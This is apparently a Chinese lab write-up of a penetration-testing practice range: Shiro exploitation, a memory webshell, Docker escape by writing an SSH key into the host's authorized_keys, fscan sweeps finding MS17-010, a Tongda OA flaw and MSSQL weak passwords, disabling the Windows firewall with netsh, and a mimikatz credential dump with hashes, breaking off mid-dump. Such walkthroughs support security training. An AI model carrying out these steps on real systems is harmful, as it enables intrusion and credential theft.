---
title: 小迪VPC四
cover: /images/covers/222532YQ65J.jpg
date: 2026-12-21 01:30:38
tags:
  - 内网靶场
  - 域渗透wp
categories:
  - 渗透靶场
---

# 信息收集

打点

![image-20260811141052703](%E5%B0%8F%E8%BF%AAVPC%E5%9B%9B/image-20260811141052703.png)

首先使用fscan进行初步扫描发现有一个shiro漏洞利用工具测试一下

![image-20260811141103197](%E5%B0%8F%E8%BF%AAVPC%E5%9B%9B/image-20260811141103197.png)

之后上传内存🐎

连接蚁剑后发现是在一个docker容器之中下一步应该进行容器逃逸

![image-20260811144645778](%E5%B0%8F%E8%BF%AAVPC%E5%9B%9B/image-20260811144645778.png)

使用cat /proc/self/status |grep Cap

发现是个特权容器

![image-20260811144711741](%E5%B0%8F%E8%BF%AAVPC%E5%9B%9B/image-20260811144711741.png)

之后进行容器逃逸即可

```
fdisk -l
Disk /dev/loop0: 74 MiB, 77545472 bytes, 151456 sectors
Units: sectors of 1 * 512 = 512 bytes
Sector size (logical/physical): 512 bytes / 512 bytes
I/O size (minimum/optimal): 512 bytes / 512 bytes
Disk /dev/loop1: 4 KiB, 4096 bytes, 8 sectors
Units: sectors of 1 * 512 = 512 bytes
Sector size (logical/physical): 512 bytes / 512 bytes
I/O size (minimum/optimal): 512 bytes / 512 bytes
Disk /dev/loop2: 62 MiB, 64970752 bytes, 126896 sectors
Units: sectors of 1 * 512 = 512 bytes
Sector size (logical/physical): 512 bytes / 512 bytes
I/O size (minimum/optimal): 512 bytes / 512 bytes
Disk /dev/loop3: 163.3 MiB, 171225088 bytes, 334424 sectors
Units: sectors of 1 * 512 = 512 bytes
Sector size (logical/physical): 512 bytes / 512 bytes
I/O size (minimum/optimal): 512 bytes / 512 bytes
Disk /dev/loop4: 400.8 MiB, 420265984 bytes, 820832 sectors
Units: sectors of 1 * 512 = 512 bytes
Sector size (logical/physical): 512 bytes / 512 bytes
I/O size (minimum/optimal): 512 bytes / 512 bytes
Disk /dev/loop5: 516.2 MiB, 541278208 bytes, 1057184 sectors
Units: sectors of 1 * 512 = 512 bytes
Sector size (logical/physical): 512 bytes / 512 bytes
I/O size (minimum/optimal): 512 bytes / 512 bytes
Disk /dev/loop6: 91.7 MiB, 96141312 bytes, 187776 sectors
Units: sectors of 1 * 512 = 512 bytes
Sector size (logical/physical): 512 bytes / 512 bytes
I/O size (minimum/optimal): 512 bytes / 512 bytes
Disk /dev/loop7: 45.9 MiB, 48091136 bytes, 93928 sectors
Units: sectors of 1 * 512 = 512 bytes
Sector size (logical/physical): 512 bytes / 512 bytes
I/O size (minimum/optimal): 512 bytes / 512 bytes
Disk /dev/sda: 20 GiB, 21474836480 bytes, 41943040 sectors
Units: sectors of 1 * 512 = 512 bytes
Sector size (logical/physical): 512 bytes / 512 bytes
I/O size (minimum/optimal): 512 bytes / 512 bytes
Disklabel type: gpt
Disk identifier: 13037800-7841-47C3-B4E9-25D34C7D9426
Device       Start      End  Sectors  Size Type
/dev/sda1     2048     4095     2048    1M BIOS boot
/dev/sda2     4096  1054719  1050624  513M EFI System
/dev/sda3  1054720 41940991 40886272 19.5G Linux filesystem
Disk /dev/loop8: 50.9 MiB, 53399552 bytes, 104296 sectors
Units: sectors of 1 * 512 = 512 bytes
Sector size (logical/physical): 512 bytes / 512 bytes
I/O size (minimum/optimal): 512 bytes / 512 bytes
Disk /dev/loop9: 284 KiB, 290816 bytes, 568 sectors
Units: sectors of 1 * 512 = 512 bytes
Sector size (logical/physical): 512 bytes / 512 bytes
I/O size (minimum/optimal): 512 bytes / 512 bytes
Disk /dev/loop10: 576 KiB, 589824 bytes, 1152 sectors
Units: sectors of 1 * 512 = 512 bytes
Sector size (logical/physical): 512 bytes / 512 bytes
(**root**:/home/test) $ touch /home/test/root/.ssh/authorized_key# 1. 先创建 .ssh 目录

mkdir -p /home/test/root/.ssh

\# 2. 设置正确的权限（重要！）

chmod 700 /home/test/root/.ssh

\# 3. 写入公钥到 authorized_keys

echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCbfC5jDchXJsE0mWm2+/U4pvUckHRyxy4KO7r4XC7+g1D/l6AC+Vp3tideeWaIL71SS/Mm8RjCap2ctLmu5AgDuwYtSGzk9uhN78tAPM/DeNy8qhKbOX1V0SwXKiDZSrUGSzIHSh3mxVwjCj9DwgthacCRDcSJmOR+dQbj6HQ85RE+XiCdkLkVEttk/eAz6gkiF97ULVWjx8TKoXYSNp+K9OkHgWQ978Wwvrvopu6z5anQ45GJ3Gnguj+iiq2Z+BwRD45pKIjt5abSpfmoKd9Bagr1W6XUSMyxlzPWuoOiSJBn5s9KiwD1Lq1M7CpuhQURw637KDzxTtjF3SbQ6SYzrI/Hkiv50/vJc1OwVfkFnUTW3MoeqdmEJmftwbH76eTgzdb8ikoaFFN2gJ1Hz42DUY5bVFig5jNlP/S64DlINh6TmJ2BHNfBv1buMkYhD1df1yTPcFkE5jiezIm3Hep/5XVV1ESbSojKJyAFhox89mhq4NCVLELC80g9QXV4EDc= root@kali" >> /123/root/.ssh/authorized_keys


\# 4. 设置 authorized_keys 文件权限

chmod 600 /123/root/.ssh/authorized_keys
```

之后使用ssh链接即可

# 内网信息收集

将其上线到vshell上并且上传fscan进行探测

```
root@kali-virtual-machine:/# ./fscan -h 192.168.111.20/24
┌──────────────────────────────────────────────┐
│    ___                              _        │
│   / _ \     ___  ___ _ __ __ _  ___| | __    │
│  / /_\/____/ __|/ __| '__/ _` |/ __| |/ /    │
│ / /_\\_____\__ \ (__| | | (_| | (__|   <     │
│ \____/     |___/\___|_|  \__,_|\___|_|\_\    │
└──────────────────────────────────────────────┘
      Fscan 2.2.0
                                                                                                                                                                                         
[*] 服务插件: jdwp, oracle, rdp, redis, cassandra ... 等36个                                                                                                                             
[*] 192.168.111.20 存活 (协议: ICMP)
[*] 192.168.111.25 存活 (协议: ICMP)
[*] ICMP响应率过低(0.8%)，启用TCP补充探测(252个主机)
[*] 参数自适应: Timeout=2701ms, ModuleThread=5, Retry=1, ICMPRate=0.05, PocNum=5
[*] 192.168.111.20:22              ssh      [Product:OpenSSH ||Version:8.9p1 Ubuntu 3ubuntu0.13] Banner:(SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.13)
[*] 192.168.111.25:3306            mysql    [Product:MySQL] Banner:(G j Host '192.168.111.20' is not allowed to connect to this MySQL server)
[*] https://192.168.111.25:902     ssl/vmware-auth [Product:VMware Authentication Daemon ||Version:1.10] Banner:(220 VMware Authentication Daemon Version 1.10: SSL Required, ServerDaemonProtoco...)                                                                                                                                                                             
[*] http://192.168.111.20:8080     http     [Product:Open Lighting Architecture daemon] Banner:(HTTP/1.1 302 Set-Cookie: JSESSIONID=600329C6B8F375AAB91250710C532711; Path=/; Ht...)
[*] POC加载完成: 总共387个，成功387个，失败0个
[+] http://192.168.111.20:8080     code:302 len:0     title:Login Page           [webpanel ipeakcms]
[*] 192.168.111.25:445             microsoft-ds [Product:Microsoft Windows SMB2] Banner:(SMB@ A < K \0@ C u Z0 j) * `( + 0 0 + 7 + 7)
[-] 插件扫描错误 192.168.111.25:445 - 目标可能不支持SMBv1
[+] SMBInfo 192.168.111.25:445 [Windows 11 (Build 26100)] N0NE SMBv2
端口扫描中（90线程） ● 100.0% [==============================] (266/266) 52/s TCP:23/1284                                                                                               
[完成] 扫描完成: 266/266 (耗时: 5.1s)
[*] 扫描完成，发现 5 个开放端口
[*] 存活主机数: 2
[-] 插件扫描错误 192.168.111.25:902 - Get "https://192.168.111.25:902": read tcp 192.168.111.20:35382->192.168.111.25:902: read: connection reset by peer
[-] 192.168.111.25:3306 mysql 未发现弱密码
[-] 192.168.111.25:445 smb 未发现弱密码
[-] 192.168.111.20:22 ssh 未发现弱密码
root@kali-virtual-machine:/# ./fscan -h 192.168.3.112/24
┌──────────────────────────────────────────────┐
│    ___                              _        │
│   / _ \     ___  ___ _ __ __ _  ___| | __    │
│  / /_\/____/ __|/ __| '__/ _` |/ __| |/ /    │
│ / /_\\_____\__ \ (__| | | (_| | (__|   <     │
│ \____/     |___/\___|_|  \__,_|\___|_|\_\    │
└──────────────────────────────────────────────┘
      Fscan 2.2.0
                                                                                                                                                                                         
[*] 服务插件: ftp, ms17010, modbus, memcached, findnet ... 等36个                                                                                                                        
[*] 192.168.3.21 存活 (协议: ICMP)
[*] 192.168.3.31 存活 (协议: ICMP)
[*] 192.168.3.32 存活 (协议: ICMP)
[*] 192.168.3.112 存活 (协议: ICMP)
[*] ICMP响应率过低(1.6%)，启用TCP补充探测(250个主机)
[*] 192.168.3.11 存活 (协议: TCP)
[*] TCP补充探测发现 1 个存活主机
[*] 参数自适应: Timeout=1000ms, ModuleThread=5, Retry=3, ICMPRate=0.05, PocNum=5
[*] 192.168.3.112:22               ssh      [Product:OpenSSH ||Version:8.9p1 Ubuntu 3ubuntu0.13] Banner:(SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.13)
[*] 192.168.3.21:445               microsoft-ds [Product:Microsoft Windows SMB2] Banner:(SMB@ A > YYE T 1 >p) /V) x LM `v + l0j <0: + 7 * H * H * H + 7 *0( & $not_define...)
[*] https://192.168.3.21           ssl      Banner:(M jz S _W > c _ E i q d4 Ke & l 9%:X / * ' $0 0 ( L h B x 0 * H 0 1 0 U OWA2010C...)
[*] 192.168.3.32:445               microsoft-ds [Product:Microsoft Windows SMB2] Banner:(SMB@ A Eo s S+@ n >p) %; HV) x `v + l0j <0: + 7 * H * H * H + 7 *0( & $not_defin...)
[*] 192.168.3.31:445               microsoft-ds [Product:Microsoft Windows SMB2] Banner:(SMB@ A u iF tmEl V om >p) HV) x `v + l0j <0: + 7 * H * H * H + 7 *0( & $not_defi...)
[-] 插件扫描错误 192.168.3.32:445 - SMB会话被拒绝
[+] SMBInfo 192.168.3.32:445 [Windows 8.1/Server 2012 R2 (Build 9600)] SQLSERVER SMBv1
[+] SMBInfo 192.168.3.31:445 [Windows 7/Server 2008 R2 (Build 7601)] WEBSERVER SMBv1
[!] MS17-010 192.168.3.31:445 [Windows Server 2008 R2 Datacenter 7601 Service Pack 1]
[*] https://192.168.3.31:3389      ssl      Banner:(I M jz S Z / Y$I % # } u " K ` R 1X rR g / 0 0 ' ? eI C 0 * H 0 1 0 U WebServer....)
[-] 插件扫描错误 192.168.3.21:445 - 读取树连接响应错误: read tcp 192.168.3.112:33818->192.168.3.21:445: read: connection reset by peer
[+] SMBInfo 192.168.3.21:445 [Windows 7/Server 2008 R2 (Build 7601)] OWA2010CN-GOD SMBv1
[+] RDP 192.168.3.31:3389 [OS:Windows 7, Service Pack 1/Windows Server 2008 R2, Service Pack 1, Build:Windows 6.1.7601, Hostname:WEBSERVER, DNSDomain:god.org, FQDN:WebServer.god.org, NetBIOSDomain:GOD]                                                                                                                                                                         
[*] https://192.168.3.21:3389      ssl      Banner:(Q M jz S N +W l L$ (R R f ] ! A p : / 0 0 J y U+ Fu V& 0 * H 0 1 0 U OWA2010CN-G...)
[+] RDP 192.168.3.21:3389 [OS:Windows 7, Service Pack 1/Windows Server 2008 R2, Service Pack 1, Build:Windows 6.1.7601, Hostname:OWA2010CN-GOD, DNSDomain:god.org, FQDN:OWA2010CN-God.god.org, NetBIOSDomain:GOD]                                                                                                                                                                 
[*] http://192.168.3.11            http     [Product:nginx] Banner:(HTTP/1.1 200 OK Server: nginx Date: Tue, 11 Aug 2026 09:03:15 GMT Content-Type: ...)
[*] https://192.168.3.32:3389      ssl      Banner:(I M jz S d C 9 H q$ R x `=y Ag sz ! ` / 0 0 z z As Mp 0 * H 0 1 0 U SqlServer.go...)
[+] RDP 192.168.3.32:3389 [OS:Windows 8.1/Windows Server 2012 R2, Build:Windows 6.3.9600, Hostname:SQLSERVER, DNSDomain:god.org, FQDN:SqlServer.god.org, NetBIOSDomain:GOD]
[-] 插件扫描错误 192.168.3.31:3389 - Get "https://192.168.3.31:3389": remote error: tls: internal error
[*] 192.168.3.21:3269             
[-] 插件扫描错误 192.168.3.21:3269 - 目标不可达: dial tcp 192.168.3.21:3269: connect: connection reset by peer
[*] 192.168.3.21:636              
[-] 插件扫描错误 192.168.3.21:636 - 目标不可达: dial tcp 192.168.3.21:636: connect: connection reset by peer
[*] POC加载完成: 总共387个，成功387个，失败0个
[-] 插件扫描错误 192.168.3.21:3389 - Get "https://192.168.3.21:3389": remote error: tls: internal error
[!] 目标: http://192.168.3.11:80
[!]   漏洞类型: tongda-user-session-disclosure                                                                                                                                           
[!]   漏洞名称: tongda-user-session-disclosure                                                                                                                                           
[!]   详细信息:                                                                                                                                                                          
[!]     作者:kzaopa(https://github.com/kzaopa)                                                                                                                                           
[!]     参考链接:http://wiki.peiqi.tech/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.7%20auth_mobi.php%20%E5%9C%A8%E7%BA%BF%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.html                                                                                                                                                                                 
[!] https://www.cnblogs.com/T0uch/p/14475551.html                                                                                                                                        
[!] https://s1xhcl.github.io/2021/03/13/%E9%80%9A%E8%BE%BEOA-v11-7-%E5%9C%A8%E7%BA%BF%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/                                             
[!]     描述:通达OA v11.7 中存在某接口查询在线用户，当用户在线时会返回 PHPSESSION使其可登录后台系统                                                                                      
[-] 插件扫描错误 192.168.3.32:3389 - Get "https://192.168.3.32:3389": read tcp 192.168.3.112:54000->192.168.3.32:3389: read: connection reset by peer
[*] http://192.168.3.31            http     [Product:Microsoft HTTPAPI httpd ||Version:2.0] Banner:(HTTP/1.1 400 Bad Request Content-Type: text/html; charset=us-ascii Server: Micro...)
[*] http://192.168.3.21            http     [Product:Microsoft HTTPAPI httpd ||Version:2.0] Banner:(HTTP/1.1 400 Bad Request Content-Type: text/html; charset=us-ascii Server: Micro...)
[*] http://192.168.3.32            http     [Product:Microsoft HTTPAPI httpd ||Version:2.0] Banner:(HTTP/1.1 400 Bad Request Content-Type: text/html; charset=us-ascii Server: Micro...)
[*] 192.168.3.21:25                smtp     [Product:Microsoft Exchange smtpd] Banner:(220 OWA2010CN-God.god.org Microsoft ESMTP MAIL Service ready at Tue, 11 Aug 2026...)
[*] 192.168.3.21:587               smtp     [Product:Microsoft Exchange smtpd] Banner:(220 OWA2010CN-God.god.org Microsoft ESMTP MAIL Service ready at Tue, 11 Aug 2026...)
[+] http://192.168.3.11            code:200 len:9367  title:None                 server:nginx [通达OA nginx tongda-oa jquery/1.10.2]
[*] 192.168.3.21:110               pop3     [Product:Microsoft Exchange 2007-2010 pop3d] Banner:(+OK The Microsoft Exchange POP3 service is ready.)
[*] 192.168.3.21:995               dps-shell [Product:Destiny DPS Mini shell] Banner:(-ERR Connection is closed. 13)
[*] 192.168.3.21:143               imap     [Product:Microsoft Exchange 2007-2010 imapd] Banner:(* OK The Microsoft Exchange IMAP4 service is ready.)
[*] 192.168.3.21:993               imap     [Product:Microsoft Exchange imapd] Banner:(* BYE Connection is closed. 14)
[+] http://192.168.3.31            code:200 len:689   title:IIS7                 server:Microsoft-IIS/7.5 [iis]
[-] 插件扫描错误 192.168.3.21:3389 - 认证失败
[*] 192.168.3.31:1433              ms-sql-s [Product:Microsoft SQL Server 2008 ||Version:10.00.5500; SP3] Banner:(% 4)
[*] 192.168.3.32:1433              ms-sql-s [Product:Microsoft SQL Server 2008 ||Version:10.00.5500; SP3] Banner:(%)
[!] MSSQL 192.168.3.31:1433 sa:admin
[-] 插件扫描错误 192.168.3.31:3389 - 认证失败
[!] MSSQL 192.168.3.32:1433 sa:admin
[-] 192.168.3.32:445 smb 未发现弱密码
[-] 192.168.3.31:445 smb 未发现弱密码
[*] http://192.168.3.112:8080      http     [Product:Open Lighting Architecture daemon] Banner:(HTTP/1.1 302 Set-Cookie: JSESSIONID=8AA28C165619F1218EF70CAD9D0E4E46; Path=/; Ht...)
[-] 192.168.3.21:445 smb 未发现弱密码
[*] 192.168.3.21:88                spark    [Product:Apache Spark]
[+] http://192.168.3.112:8080      code:302 len:0     title:Login Page           [webpanel ipeakcms]
[*] http://192.168.3.31:139        http     [Product:Open Lighting Architecture daemon]
[*] http://192.168.3.21:139        http     [Product:Open Lighting Architecture daemon]
[*] http://192.168.3.32:139        http     [Product:Open Lighting Architecture daemon]
[-] 插件扫描错误 192.168.3.31:139 - 读取SMB Session Setup响应失败: EOF
[-] 插件扫描错误 192.168.3.21:139 - 读取SMB Session Setup响应失败: EOF
[-] 插件扫描错误 192.168.3.31:139 - SMB协议探测失败: 读取SMBv2协商响应失败: 消息长度过大: 2197815297
[-] 插件扫描错误 192.168.3.32:139 - 读取SMB Session Setup响应失败: EOF
[-] 插件扫描错误 192.168.3.21:139 - SMB协议探测失败: 读取SMBv2协商响应失败: 消息长度过大: 2197815297
[*] 192.168.3.21:389               ldap     [Product:Microsoft Windows Active Directory LDAP] Banner:(0 d 0 0 & currentTime1 20260811090318.0Z0 P subschemaSubentry1 7 5CN=Aggregate,C...)                                                                                                                                                                                        
[-] 插件扫描错误 192.168.3.32:139 - SMB协议探测失败: 读取SMBv2协商响应失败: 消息长度过大: 2197815297
[-] 192.168.3.21:389 ldap 未发现弱密码
[+] http://192.168.3.21            code:403 len:1157  title:None                 server:Microsoft-IIS/7.5 [iis]
[+] https://192.168.3.21           code:200 len:689   title:IIS7                 server:Microsoft-IIS/7.5 [iis]
[*] 192.168.3.21:3268              ldap     [Product:Microsoft Windows Active Directory LDAP] Banner:(0 d 0 0 & currentTime1 20260811090318.0Z0 P subschemaSubentry1 7 5CN=Aggregate,C...)                                                                                                                                                                                        
[*] http://192.168.3.32:5985       http     [Product:Open Lighting Architecture daemon] Banner:(HTTP/1.1 404 Not Found Content-Type: text/html; charset=us-ascii Server: Microso...)
[*] http://192.168.3.32:5985       code:404 len:315   title:Not Found            server:Microsoft-HTTPAPI/2.0
[-] 插件扫描错误 192.168.3.21:139 - Get "http://192.168.3.21:139": net/http: HTTP/1.x transport connection broken: malformed HTTP response "\x83\x00\x00\x01\x8f"
[-] 插件扫描错误 192.168.3.31:139 - Get "http://192.168.3.31:139": net/http: HTTP/1.x transport connection broken: malformed HTTP response "\x83\x00\x00\x01\x8f"
[-] 插件扫描错误 192.168.3.32:139 - Get "http://192.168.3.32:139": net/http: HTTP/1.x transport connection broken: malformed HTTP response "\x83\x00\x00\x01\x8f"
[-] 192.168.3.21:3268 ldap 未发现弱密码
[+] http://192.168.3.32            code:200 len:701   title:IIS Windows Server   server:Microsoft-IIS/8.5 [iis]
[*] 192.168.3.21:53                domain   [Product:Microsoft DNS ||Version:6.1.7601 (1DB1446A)] Banner:(L version bind X "!Microsoft DNS 6.1.7601 (1DB1446A))
[*] 192.168.3.21:135               msrpc    [Product:Microsoft Windows RPC] Banner:(@)
[*] 192.168.3.31:135               msrpc    [Product:Microsoft Windows RPC] Banner:(@)
[+] NetInfo 192.168.3.31:135 [WebServer]
[+] NetInfo 192.168.3.31:135   -> 192.168.3.31                                                                                                                                           
[*] 192.168.3.32:135               msrpc    [Product:Microsoft Windows RPC] Banner:(@)
[+] NetInfo 192.168.3.32:135 [SqlServer]
[+] NetInfo 192.168.3.32:135   -> 192.168.3.32                                                                                                                                           
[+] NetInfo 192.168.3.21:135 [OWA2010CN-God]
[+] NetInfo 192.168.3.21:135   -> 192.168.3.21                                                                                                                                           
[*] 192.168.3.21:5060             
端口扫描中（74线程） ● 100.0% [==============================] (665/665) 30/s TCP:2089/2177                                                                                             
[完成] 扫描完成: 665/665 (耗时: 22.2s)
[*] 扫描完成，发现 35 个开放端口
[*] 存活主机数: 5
[-] 192.168.3.21:587 smtp 未发现弱密码
[-] 192.168.3.21:25 smtp 未发现弱密码
[-] 192.168.3.112:22 ssh 未发现弱密码
[-] 插件扫描错误 192.168.3.32:3389 - context deadline exceeded
[*] 扫描任务完成，耗时 3m0.5s，已扫描 73 个目标
[-] 错误: context deadline exceeded

```

分别扫描了两个内网网段分别是

192.168.111.20/24

192.168.3.112/24

内网信息总结

```
存活主机列表（共5台）
text
192.168.3.11  - 通达OA服务器 (nginx)
192.168.3.21  - Windows Server 2008 R2 (Exchange + AD域控)
192.168.3.31  - Windows Server 2008 R2 (IIS7.5 + MSSQL)
192.168.3.32  - Windows Server 2012 R2 (IIS8.5 + MSSQL)
192.168.3.112 - Ubuntu (OLA服务 + SSH)
高危漏洞汇总
text
[MS17-010 永恒之蓝]
主机: 192.168.3.31:445
系统: Windows Server 2008 R2 Datacenter SP1
风险: 远程代码执行

[通达OA Session泄露]
主机: http://192.168.3.11:80
漏洞: tongda-user-session-disclosure (v11.7)
风险: 获取PHPSESSION登录后台

[MSSQL 弱口令]
主机1: 192.168.3.31:1433 账号: sa/admin
主机2: 192.168.3.32:1433 账号: swa/admin
风险: 数据库最高权限，可执行系统命令
各主机开放端口详情
text
192.168.3.21 (域控/Exchange):
  25/tcp   - SMTP (Exchange)
  53/tcp   - DNS (Microsoft)
  88/tcp   - Apache Spark
  110/tcp  - POP3 (Exchange)
  135/tcp  - RPC
  143/tcp  - IMAP (Exchange)
  389/tcp  - LDAP
  445/tcp  - SMB
  587/tcp  - SMTP (Exchange)
  636/tcp  - LDAPS (连接重置)
  993/tcp  - IMAPS (Exchange)
  995/tcp  - DPS-Shell
  3268/tcp - LDAP (AD)
  3269/tcp - LDAPS (连接重置)
  3389/tcp - RDP
  5060/tcp - SIP

192.168.3.31 (Web服务器):
  80/tcp   - IIS 7.5
  135/tcp  - RPC
  139/tcp  - NetBIOS (异常)
  445/tcp  - SMB
  1433/tcp - MSSQL (sa/admin)
  3389/tcp - RDP

192.168.3.32 (SQL服务器):
  80/tcp   - IIS 8.5
  135/tcp  - RPC
  139/tcp  - NetBIOS (异常)
  445/tcp  - SMB (会话拒绝)
  1433/tcp - MSSQL (sa/admin)
  3389/tcp - RDP
  5985/tcp - WinRM (404)

192.168.3.11 (通达OA):
  80/tcp   - nginx / 通达OA v11.7

192.168.3.112 (本机):
  22/tcp   - SSH (OpenSSH 8.9p1)
  8080/tcp - OLA Web面板 (IPEAKCMS)

```

重点关键

```
[!] 目标: http://192.168.3.11:80
[!]   漏洞类型: tongda-user-session-disclosure                                             [!]   漏洞名称: tongda-user-session-disclosure                                             
[!]   详细信息:                                                                             
[!]     作者:kzaopa(https://github.com/kzaopa)                                             
[!]     参考链接:http://wiki.peiqi.tech/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.7%20auth_mobi.php%20%E5%9C%A8%E7%BA%BF%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.html  [!] https://www.cnblogs.com/T0uch/p/14475551.html                                         
[!] https://s1xhcl.github.io/2021/03/13/%E9%80%9A%E8%BE%BEOA-v11-7-%E5%9C%A8%E7%BA%BF%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/                                             
[!]     描述:通达OA v11.7 中存在某接口查询在线用户，当用户在线时会返回 PHPSESSION使其可登录后台系统   
```

# 第二台

接下来通过vshell部署代理来进行针对通达oa的利用

![image-20260811174016436](%E5%B0%8F%E8%BF%AAVPC%E5%9B%9B/image-20260811174016436.png)

搭建代理之后对工具也进行配置

使用oa工具

![image-20260811194810891](%E5%B0%8F%E8%BF%AAVPC%E5%9B%9B/image-20260811194810891.png)

上传木马再使用蚁剑连接即可

![image-20260811194900599](%E5%B0%8F%E8%BF%AAVPC%E5%9B%9B/image-20260811194900599.png)

![image-20260811194918913](%E5%B0%8F%E8%BF%AAVPC%E5%9B%9B/image-20260811194918913.png)

连接上蚁剑之后我们发现这是一个windows系统，我们上传个正向shell连接到vshell上去

注意需要关闭防火墙再进行操作

```
 
c:\> netsh advfirewall set allprofiles state off
ȷ����

```

![image-20260814164313397](%E5%B0%8F%E8%BF%AAVPC%E5%9B%9B/image-20260814164313397.png)

上传上去之后进一步信息收集

```

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz(commandline) # privilege::Debug
Privilege '20' OK

mimikatz(commandline) # sekurlsa::logonpasswords

Authentication Id : 0 ; 86116 (00000000:00015064)
Session           : Interactive from 1
User Name         : DWM-1
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 2026/9/27 14:52:05
SID               : S-1-5-90-0-1
	msv :	
	 [00000003] Primary
	 * Username : OA$
	 * Domain   : GOD
	 * NTLM     : 27880d4d062abb2c9c3797918ee11b88
	 * SHA1     : b566052964233d4ac117244a8586032bdafe14ba
	tspkg :	
	wdigest :	
	 * Username : OA$
	 * Domain   : GOD
	 * Password : (null)
	kerberos :	
	 * Username : OA$
	 * Domain   : god.org
	 * Password : 6f c9 3d a2 31 dd d7 12 77 17 88 b6 83 cd b3 03 29 48 7e 37 3e 2f 10 5f 06 0a 92 dc 5f cc bd 29 25 4c 62 d5 e1 2d 31 af 25 56 9a c4 4e f2 8d c8 7b fb 87 a5 50 b8 b2 dd 81 f2 92 78 b2 06 cd d1 d8 b3 0e b5 47 93 3c 88 fb e0 5a fb 1a ac 33 80 34 e3 c2 8e b4 97 b3 4b ab 20 e7 6c 9e 7f e6 5b f2 8b ae 5a a0 68 02 d4 b0 53 a1 9b ba 18 72 59 39 26 13 ef e9 9a 6c ac 53 d0 11 e2 20 18 34 35 a6 45 22 4e 9a 20 88 f3 eb 81 c7 d4 ba 3e c2 bb 56 cd 42 6a cf 1c 01 dd 32 16 f1 79 f9 3f 09 25 cd 32 15 c3 4c 34 ce bf c5 89 76 68 c7 4d 61 3a 92 74 ad cc 24 45 30 7d f6 23 5b 2e 2f a1 7c 8a 9a 7d a7 b1 63 ff f0 31 43 de eb d3 df 64 2c e8 21 85 fe 5d 86 8c da 00 82 a7 67 b4 2a 58 05 0d da 22 10 b5 ef 32 af 8d 33 13 37 76 46 13 88 d6 
	ssp :	
	credman :	

Authentication Id : 0 ; 86099 (00000000:00015053)
Session           : Interactive from 1
User Name         : DWM-1
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 2026/9/27 14:52:05
SID               : S-1-5-90-0-1
	msv :	
	 [00000003] Primary
	 * Username : OA$
	 * Domain   : GOD
	 * NTLM     : 7c617ab0aa175985a87bdbefc54747f3
	 * SHA1     : eec80b2abf75216e3875af065f947c3445374836
	tspkg :	
	wdigest :	
	 * Username : OA$
	 * Domain   : GOD
	 * Password : (null)
	kerberos :	
	 * Username : OA$
	 * Domain   : god.org
	 * Password : 8e b9 5d c1 87 4f 57 2d d6 19 54 62 08 9f 8a 72 de 47 0a d9 f0 c5 4f 56 3f 4e 98 a1 67 7c cf 03 2d 2c 12 24 33 fa a7 95 17 21 13 48 fd 6c 31 e2 e0 fd ba eb 96 33 3a ab c9 73 0f b0 a1 96 96 ed 05 31 7b ba 02 97 6a e8 df f8 98 a0 dd 5d 8a 73 35 ea df 07 16 07 91 ce ff ca 0a 9f 16 8c 73 c6 bb 1a bf 81 9b ab 7e 3b ec 33 ec ab cf 2b 3f db e7 6f 62 02 ae 5c ec 9a 04 07 60 74 09 b3 c9 2f 02 d6 61 9e fb 4a ca ec 90 e5 4c 21 1a ca dd 7d db a5 4f e3 a4 ff fb 9a 54 6b a8 39 9b 46 f1 45 73 49 68 b7 84 85 b8 8b ed 56 4d 18 55 94 3c 4f be 77 a0 63 47 8f 0a 46 18 be 30 8f f1 7d d4 bd 8b 54 91 a8 23 c1 6e ba 11 ec f0 b5 f4 0a 30 2a 2c b3 47 5a 2c d6 ad 2a 47 b2 ce 59 72 c6 99 2c fa f7 af a8 2f fd 69 18 e9 2d 98 1e b6 49 8a 7b 
	ssp :	
	credman :	

Authentication Id : 0 ; 997 (00000000:000003e5)
Session           : Service from 0
User Name         : LOCAL SERVICE
Domain            : NT AUTHORITY
Logon Server      : (null)
Logon Time        : 2026/9/27 14:52:04
SID               : S-1-5-19
	msv :	
	tspkg :	
	wdigest :	
	 * Username : (null)
	 * Domain   : (null)
	 * Password : (null)
	kerberos :	
	 * Username : (null)
	 * Domain   : (null)
	 * Password : (null)
	ssp :	
	credman :	

Authentication Id : 0 ; 996 (00000000:000003e4)
Session           : Service from 0
User Name         : OA$
Domain            : GOD
Logon Server      : (null)
Logon Time        : 2026/9/27 14:52:03
SID               : S-1-5-20
	msv :	
	 [00000003] Primary
	 * Username : OA$
	 * Domain   : GOD
	 * NTLM     : 7c617ab0aa175985a87bdbefc54747f3
	 * SHA1     : eec80b2abf75216e3875af065f947c3445374836
	tspkg :	
	wdigest :	
	 * Username : OA$
	 * Domain   : GOD
	 * Password : (null)
	kerberos :	
	 * Username : oa$
	 * Domain   : GOD.ORG
